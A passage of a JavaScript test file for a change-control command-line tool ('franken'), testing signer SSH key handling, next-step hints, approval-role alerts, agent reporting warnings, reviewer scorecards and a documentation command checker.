  assert.ok(!fs.readFileSync(project.file('qms/signers.json'), 'utf8').includes('not a key') && !fs.readFileSync(project.file('qms/signers.json'), 'utf8').includes('Bo Garbage'))
  assert.match(signerKey.run(human, { opts: { id: 'ana', ssh_key: keyFile } }).text, /Gave an SSH key to ana/)
  const ana = JSON.parse(fs.readFileSync(project.file('qms/signers.json'), 'utf8')).signers.find((signer) => signer.id === 'ana')
  assert.equal(ana.ssh_public_key, 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEtleUZvckFuYU9ubHkAAAAAAAAAAAAAAAAAAAAAAAAA ana')
})

// ---------------------------------------------------------------------------------------------------------
// What the state says to do next

test('state: the next step for the requirements gate follows what it is waiting for', async (t) => {
  const t1 = setup(t, { tier: 'T2' })
  const dev = t1.agent('implementer')
  openChange(dev, { title: 'No statements yet', reason: 'A fresh project with no human record.', scope: ['code/**'] })
  assert.match(buildState(dev).changes[0].next_step, /^\.\/franken human new /)
  const { statement } = seedStatement(t1)
  assert.match(buildState(dev).changes[0].next_step, new RegExp(`req add CR-0001 .*--source ${statement}`))

  const t3 = setup(t, { tier: 'T3', demo: true })
  const { record, statement: source } = seedStatement(t3)
  const dev3 = t3.agent('implementer')
  const { id } = openChange(dev3, { title: 'Waiting on a human', reason: 'The only source is not attested.', scope: ['code/**'] })
  addRequirement(dev3, id, { text: 'Something the human said.', acceptance: 'A run shows it.', sources: [source] })
  const change = buildState(dev3).changes[0]
  assert.equal(change.awaiting, 'human')
  assert.equal(change.next_step, `./franken human attest ${record}`)
})

test('state: a requirement with no acceptance criterion is retired and added again, not joined by another', (t) => {
  const project = setup(t, { tier: 'T2' })
  const { statement } = seedStatement(project)
  const dev = project.agent('implementer')
  const { id } = openChange(dev, { title: 'No acceptance yet', reason: 'The requirement was written without a test.', scope: ['code/**'] })
  addRequirement(dev, id, { text: 'Something the human said.', acceptance: '', sources: [statement] })
  const change = buildState(dev).changes[0]
  assert.equal(change.phase, 'requirements')
  assert.match(change.next_step, new RegExp(`^\\./franken req retire ${id} --id R1 --reason "it has no acceptance criterion", then \\./franken req add ${id} .*--acceptance .*--source ${statement}$`))
})

test('state: a withdrawn source with nothing else to cite says to record a statement first', (t) => {
  const project = setup(t, { tier: 'T2' })
  const { record, statement } = seedStatement(project)
  const dev = project.agent('implementer')
  const { id } = openChange(dev, { title: 'Cite then withdraw', reason: 'The only source is withdrawn.', scope: ['code/**'] })
  addRequirement(dev, id, { text: 'Something the human said.', acceptance: 'A run shows it.', sources: [statement] })
  withdrawStatement(project.agent('scribe'), record, { id: statement, reason: 'Recorded against the wrong speaker.' })
  const step = buildState(dev).changes[0].next_step
  assert.match(step, /^\.\/franken human new /)
  assert.match(step, new RegExp(`then \\./franken req retire ${id} --id R1 `))
  assert.doesNotMatch(step, /--source HS-<id>/)
})

test('state: at T3 the attention list names a role no active signer holds and a signer with no SSH key', (t) => {
  const project = setup(t, { tier: 'T3', signers: [{ id: 'ana', name: 'Ana Rivera', email: 'ana@example.test', roles: ['owner'], status: 'active' }] })
  const inbox = buildState(project.agent('reader')).inbox
  const quality = inbox.find((item) => item.title === 'No active signer holds the quality role')
  assert.ok(quality, inbox.map((item) => item.title).join('; '))
  assert.match(quality.command, /signer add .*--role quality --ssh-key/)
  const keyless = inbox.find((item) => item.title === 'Ana Rivera has no SSH key')
  assert.ok(keyless)
  assert.equal(keyless.command, './franken signer key --id ana --ssh-key <path to .pub>')
  // A demo project signs with simulated signatures: no key is asked for.
  const demo = setup(t, { tier: 'T3', demo: true })
  assert.ok(!buildState(demo.agent('reader')).inbox.some((item) => /has no SSH key|No active signer holds/.test(item.title)))
})

test('state: at T3 the attention list says when one person holds every approval role, or no one can sign', (t) => {
  const key = 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIKeyForAnaOnly ana'
  const both = setup(t, { tier: 'T3', signers: [{ id: 'ana', name: 'Ana Rivera', email: 'ana@example.test', roles: ['owner', 'quality'], status: 'active', ssh_public_key: key }] })
  let inbox = buildState(both.agent('reader')).inbox
  const distinct = inbox.find((item) => item.title === 'The approval roles need 2 different people')
  assert.ok(distinct, inbox.map((item) => item.title).join('; '))
  assert.match(distinct.detail, /needs owner and quality signed by different people, and only Ana Rivera holds them/)
  assert.match(distinct.command, /signer add .*--role owner --ssh-key/)
  // Two people who can fill the two roles between them: no alert.
  const two = setup(t, { tier: 'T3', signers: [{ id: 'ana', name: 'Ana Rivera', email: 'ana@example.test', roles: ['owner', 'quality'], status: 'active', ssh_public_key: key }, { id: 'luis', name: 'Luis Ortega', email: 'luis@example.test', roles: ['quality'], status: 'active', ssh_public_key: key }] })
  assert.ok(!buildState(two.agent('reader')).inbox.some((item) => /different people|No active signer holds/.test(item.title)))
  // No signer at all: the alert names the roles the approval needs.
  const none = setup(t, { tier: 'T3', signers: [] })
  inbox = buildState(none.agent('reader')).inbox
  const empty = inbox.find((item) => item.title === 'No one can sign yet')
  assert.match(empty.detail, /Tier T3 approval needs owner and quality, held by 2 different people/)
})

// ---------------------------------------------------------------------------------------------------------
// The control room's agent form and the scorecards

test('agent form: a specialist reporting to another specialist, or across departments, gets the same warning as agents check', () => {
  const agents = [
    { id: 'crm-director', role: 'director', department: 'crm' },
    { id: 'outreach-specialist', role: 'specialist', department: 'crm' },
    { id: 'skeptic', role: 'verifier', department: 'quality' },
  ]
  const draft = { id: 'helper-bot', role: 'specialist', department: 'crm', tools: [] }
  const codes = (reports_to) => agentProblems({ ...draft, reports_to }, { agentIds: agents.map((agent) => agent.id), agents }).map((problem) => `${problem.level ?? 'error'}:${problem.code}`)
  assert.deepEqual(codes('outreach-specialist'), ['warn:manager-not-director'])
  assert.deepEqual(codes('skeptic'), ['warn:manager-not-director', 'warn:cross-department'])
  assert.deepEqual(codes('crm-director'), [])
})

test('scorecards: the rejections by version add up to the rejections on the card', async (t) => {
  const project = setup(t, { tier: 'T2' })
  const { statement } = seedStatement(project)
  const { id, dev } = defineAndBuild(project, { statement, author: 'content-writer' })
  addEvidenceRun(dev, id, { command: PASSING, covers: ['R1'] })
  recordReview(project.agent('skeptic'), id, { verdict: 'reject', reasoning: 'Wrong.', findings: [{ severity: 'major', claim: 'Wrong.', proof: 'Read it.' }] })
  recordWork(dev, id, { summary: 'Fixed.' })
  addEvidenceRun(dev, id, { command: PASSING, covers: ['R1'] })
  recordReview(project.agent('skeptic'), id, { verdict: 'approve', reasoning: 'Fixed.' })
  await signChange(project.human('ana'), id, { as: 'ana', meaning: 'rejection', reason: 'Still not what I asked.' })
  const card = agentScorecards([inspect(project, id)]).find((item) => item.id === 'content-writer')
  assert.equal(card.rejections_received, 2)
  assert.equal(Object.values(card.by_version).reduce((total, version) => total + version.rejected, 0), 2)
})

// ---------------------------------------------------------------------------------------------------------
// The docs check, `next`, `list` and the T0 check summary

test('docs check: an unknown option after a quoted value, two commands on one line, a mermaid label, HTML', async () => {
  const commands = await loadCommands()
  const messages = (text) => findProblems(text, commands).map((problem) => problem.message)
  assert.deepEqual(messages('Try `./franken open --title "x" --reason "y" --no-such-option z`.'), ['"./franken open" has no option --no-such-option'])
  assert.deepEqual(messages('Try `./franken review CR-1 --verdict approve --bogus`.'), ['"./franken review" has no option --bogus'])
  assert.deepEqual(messages('Run ./franken status and then ./franken frobnicate --x.'), ['"./franken frobnicate" is not a command'])
  assert.deepEqual(messages('  A["Change record<br/>./franken open"] --> B["Requirements<br/>./franken req add"]'), [])
  assert.deepEqual(messages('  A["Change record<br/>./franken opne"] --> B["Requirements<br/>./franken req add --bogus"]'), ['"./franken opne" is not a command', '"./franken req add" has no option --bogus'])
  assert.deepEqual(messages('<p>It comes from ./franken status and ./franken state.</p>'), [])
  assert.deepEqual(messages('"command": "./franken open --title \\"x\\" --nope"'), ['"./franken open" has no option --nope'])
  // An option after a closing bracket in prose, and after an escaped quote inside a plain quoted value.
  assert.deepEqual(messages('./franken open --title x (draft) --nope'), ['"./franken open" has no option --nope'])
  assert.deepEqual(messages('./franken open --reason "say \\"hi\\"" --nope'), ['"./franken open" has no option --nope'])
  assert.deepEqual(messages('(run ./franken verify) and then --whatever'), [])
})

test('docs check: the scaffold that becomes every new project is scanned', async (t) => {
  const source = fs.readFileSync(path.join(REPO, 'tools/franken/checks/docs-commands.mjs'), 'utf8')
  assert.match(source, /'tools\/franken\/scaffold\/\*\*'/)
})

test('docs check: the contributor guide and the security policy are scanned', async (t) => {
  const source = fs.readFileSync(path.join(REPO, 'tools/franken/checks/docs-commands.mjs'), 'utf8')
  for (const file of ['CONTRIBUTING.md', 'SECURITY.md']) assert.ok(source.includes(`'${file}'`), `${file} is in SCANNED`)
})

test('next prints the next free id; list says it shows open changes; T0 check counts what is not covered', (t) => {
  const project = setup(t, { tier: 'T0' })
  initGit(project.root)
  commitAll(project.root, 'base')
  const next = cli(project, ['next', '--json'])
  assert.equal(next.json.next, 'CR-0001')
  assert.match(cli(project, ['next']).stdout, /CR-0001 is the next free change id/)
  assert.match(cli(project, ['help']).stdout, /list +Open change records/)
  project.write('code/greeting.mjs', 'export default 1\n')
  const check = cli(project, ['check'])
  assert.equal(check.status, 0)
  assert.match(check.stdout, /1 changed governed file\(s\), 1 of them not covered \(this tier only warns\)/)
  assert.doesNotMatch(check.stdout, /all covered/)
})
